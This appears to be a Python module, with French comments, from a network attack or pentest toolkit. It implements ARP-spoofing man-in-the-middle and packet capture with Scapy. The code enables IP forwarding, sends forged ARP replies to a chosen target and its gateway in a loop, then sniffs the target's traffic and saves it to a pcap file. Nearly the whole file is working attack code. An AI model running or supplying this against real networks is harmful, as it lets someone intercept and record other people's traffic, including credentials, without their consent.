import subprocess
import time
import os
from scapy.all import *
from config.settings import Config
from core.utils.monitor_mode import MonitorMode
from core.utils.logger import AuditLogger

class MITMAttack:
    def __init__(self, interface="wlan0"):
        self.interface = interface
        self.monitor = MonitorMode(interface)
        self.logger = AuditLogger()
        
    def arp_spoofing(self, target_ip, gateway_ip, duration=300):
        """Attaque MITM par ARP Spoofing"""
        logs = []
        logs.append(f"[*] Démarrage ARP Spoofing: {target_ip} <-> {gateway_ip}")
        
        try:
            # Activer le forwarding IP
            subprocess.run(["sudo", "sysctl", "net.ipv4.ip_forward=1"], check=True)
            logs.append("[*] IP Forwarding activé")
            
            # Obtenir les adresses MAC
            target_mac = self._get_mac(target_ip)
            gateway_mac = self._get_mac(gateway_ip)
            
            if not target_mac or not gateway_mac:
                logs.append("[-] Impossible d'obtenir les adresses MAC")
                return False, logs
            
            logs.append(f"[*] Target MAC: {target_mac}")
            logs.append(f"[*] Gateway MAC: {gateway_mac}")
            
            # Lancer l'ARP Spoofing
            start_time = time.time()
            packets_sent = 0
            
            while time.time() - start_time < duration:
                # Dire à la cible que nous sommes la passerelle
                arp_target = ARP(op=2, pdst=target_ip, hwdst=target_mac, 
                               psrc=gateway_ip)
                
                # Dire à la passerelle que nous sommes la cible
                arp_gateway = ARP(op=2, pdst=gateway_ip, hwdst=gateway_mac, 
                                psrc=target_ip)
                
                send(arp_target, verbose=False)
                send(arp_gateway, verbose=False)
                
                packets_sent += 2
                time.sleep(2)
                
                if packets_sent % 20 == 0:
                    logs.append(f"[*] {packets_sent} paquets ARP envoyés...")
            
            logs.append(f"[+] ARP Spoofing terminé: {packets_sent} paquets envoyés")
            self.logger.log_attack("ARP_SPOOF", f"{target_ip}-{gateway_ip}", "SUCCESS", 
                                 {"packets": packets_sent})
            
            return True, logs
            
        except Exception as e:
            logs.append(f"[-] Erreur ARP Spoofing: {e}")
            return False, logs
    
    def _get_mac(self, ip):
        """Obtient l'adresse MAC pour une IP donnée"""
        try:
            arp_request = ARP(pdst=ip)
            broadcast = Ether(dst="ff:ff:ff:ff:ff:ff")
            arp_request_broadcast = broadcast / arp_request
            answered_list = srp(arp_request_broadcast, timeout=2, verbose=False)[0]
            
            if answered_list:
                return answered_list[0][1].hwsrc
            return None
            
        except:
            return None
    
    def packet_capture(self, target_ip, duration=300):
        """Capture de paquets pour l'analyse"""
        logs = []
        logs.append(f"[*] Capture de paquets pour {target_ip}")
        
        try:
            capture_file = os.path.join(Config.CAPTURES_DIR, 
                                      f"mitm_capture_{int(time.time())}.pcap")
            
            # Filtrer les paquets de la cible
            filter_str = f"host {target_ip}"
            
            logs.append(f"[*] Capture en cours vers {capture_file}")
            packets = sniff(filter=filter_str, timeout=duration, count=1000)
            
            # Sauvegarder la capture
            wrpcap(capture_file, packets)
            
            logs.append(f"[+] {len(packets)} paquets capturés")
            logs.append(f"[+] Capture sauvée: {capture_file}")
            
            self.logger.log_attack("PACKET_CAPTURE", target_ip, "SUCCESS", 
                                 {"packets": len(packets), "file": capture_file})
            
            return True, logs
            
        except Exception as e:
            logs.append(f"[-] Erreur capture: {e}")
            return False, logs
